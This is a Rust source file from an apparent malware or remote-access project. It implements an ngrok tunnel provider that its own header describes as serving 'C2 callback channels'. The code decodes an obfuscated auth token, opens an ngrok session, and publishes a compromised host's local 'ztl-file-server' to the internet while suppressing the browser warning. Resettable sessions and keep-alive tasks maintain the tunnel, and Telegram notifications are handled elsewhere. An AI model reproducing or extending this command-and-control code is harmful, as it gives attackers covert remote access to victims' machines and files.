//! # Ngrok Integration — Tunnel Provider
//!
//! Creates ngrok tunnels for C2 callback channels.
//!
//! ## Design Rules (post-audit)
//!
//! 1. **No Telegram here** — caller (ConnectivityMonitor) owns notifications.
//! 2. **Resettable Session** — session stored in `tokio::sync::RwLock`, not `OnceCell`.
//!    If muxado/TLS connection dies, session can be dropped and recreated.
//! 3. **CancellationToken** — old keep-alive tasks killed before new ones start.
//! 4. **tokio::sync::Mutex** — no std::sync::Mutex in async context.
//! 5. **Return URL or error** — no empty-string sentinel.

use crate::core::config::Config;
use crate::security::encryption::aa27;
use log::{info, error, warn};
use tokio::sync::RwLock;
use tokio_util::sync::CancellationToken;
use url::Url;
use ngrok::config::ForwarderBuilder;
use ngrok::tunnel::EndpointInfo;

// ═══════════════════════════════════════════════════════════════
// SESSION — resettable via RwLock (not OnceCell)
// ═══════════════════════════════════════════════════════════════

static NGROK_SESSION: RwLock<Option<ngrok::Session>> = RwLock::const_new(None);

/// Get cached session or create new one. If session exists, reuse it.
/// If creation fails or session was reset, creates fresh one.
async fn get_or_create_session() -> Result<ngrok::Session, String> {
    // Fast path: return existing session
    {
        let guard = NGROK_SESSION.read().await;
        if let Some(session) = guard.as_ref() {
            return Ok(session.clone());
        }
    }

    // Slow path: create new session
    let config = Config::new();
    let auth_token = aa27(config.na.clone());

    info!("[ngrok] Creating session (TLS handshake)");
    let session = ngrok::Session::builder()
        .authtoken(&auth_token)
        .connect()
        .await
        .map_err(|e| format!("Session connect failed: {}", e))?;

    // Cache it
    {
        let mut guard = NGROK_SESSION.write().await;
        *guard = Some(session.clone());
    }

    Ok(session)
}

/// Drop cached session. Next call to get_or_create_session will create fresh one.
/// Use when muxado/stream errors indicate dead connection.
pub async fn reset_session() {
    let mut guard = NGROK_SESSION.write().await;
    if guard.is_some() {
        warn!("[ngrok] Session reset — next tunnel will create fresh TLS connection");
        *guard = None;
    }
}

// ═══════════════════════════════════════════════════════════════
// CANCELLATION — kill old keep-alive before starting new one
// Uses tokio::sync::Mutex (not std) for async safety
// ═══════════════════════════════════════════════════════════════

static ACTIVE_CANCEL_TOKEN: tokio::sync::Mutex<Option<CancellationToken>> =
    tokio::sync::Mutex::const_new(None);

/// Cancel previous background keep-alive task if running.
async fn cancel_previous_keepalive() {
    let mut guard = ACTIVE_CANCEL_TOKEN.lock().await;
    if let Some(token) = guard.take() {
        warn!("[ngrok] Cancelling previous keep-alive task");
        token.cancel();
    }
}

// ═══════════════════════════════════════════════════════════════
// PUBLIC API
// ═══════════════════════════════════════════════════════════════

/// Create ngrok tunnel for given port. Returns public URL on success.
///
/// - Reuses cached `ngrok::Session` (resettable if connection dies)
/// - Cancels previous keep-alive task before starting new one
/// - Does NOT send Telegram — caller handles notifications
/// - Returns `String` (URL) on success, empty string on failure (legacy compat)
pub async fn setup_ngrok_tunnel(port: u16) -> String {
    match create_tunnel(port).await {
        Ok(url) => url,
        Err(e) => {
            error!("[ngrok] Tunnel creation failed: {}", e);
            // If creation failed, session may be corrupt — reset it
            reset_session().await;
            String::new()
        }
    }
}

/// Internal: create tunnel with proper error handling.
async fn create_tunnel(port: u16) -> Result<String, String> {
    // Kill old keep-alive first
    cancel_previous_keepalive().await;

    let session = get_or_create_session().await?;

    let local_url = format!("http://localhost:{}", port);
    info!("[ngrok] Creating listener → {}", local_url);

    let parsed_url = Url::parse(&local_url)
        .map_err(|e| format!("URL parse error: {}", e))?;

    let listener = session
        .http_endpoint()
        .forwards_to(parsed_url.clone())
        .metadata("ztl-file-server")
        .request_header("ngrok-skip-browser-warning", "true")
        .listen_and_forward(parsed_url)
        .await
        .map_err(|e| {
            // Listener failure often means dead session — will be reset in caller
            format!("Listener creation failed: {}", e)
        })?;

    let url = listener.url().to_string();
    info!("[ngrok] Tunnel live: {}", url);

    // Spawn cancellable keep-alive (holds listener ownership)
    let token = CancellationToken::new();
    let child_token = token.clone();

    {
        let mut guard = ACTIVE_CANCEL_TOKEN.lock().await;
        *guard = Some(token);
    }

    tokio::spawn(async move {
        info!("[ngrok] Keep-alive task started");
        child_token.cancelled().await;
        drop(listener);
        info!("[ngrok] Keep-alive task stopped, tunnel closed");
    });

    Ok(url)
}
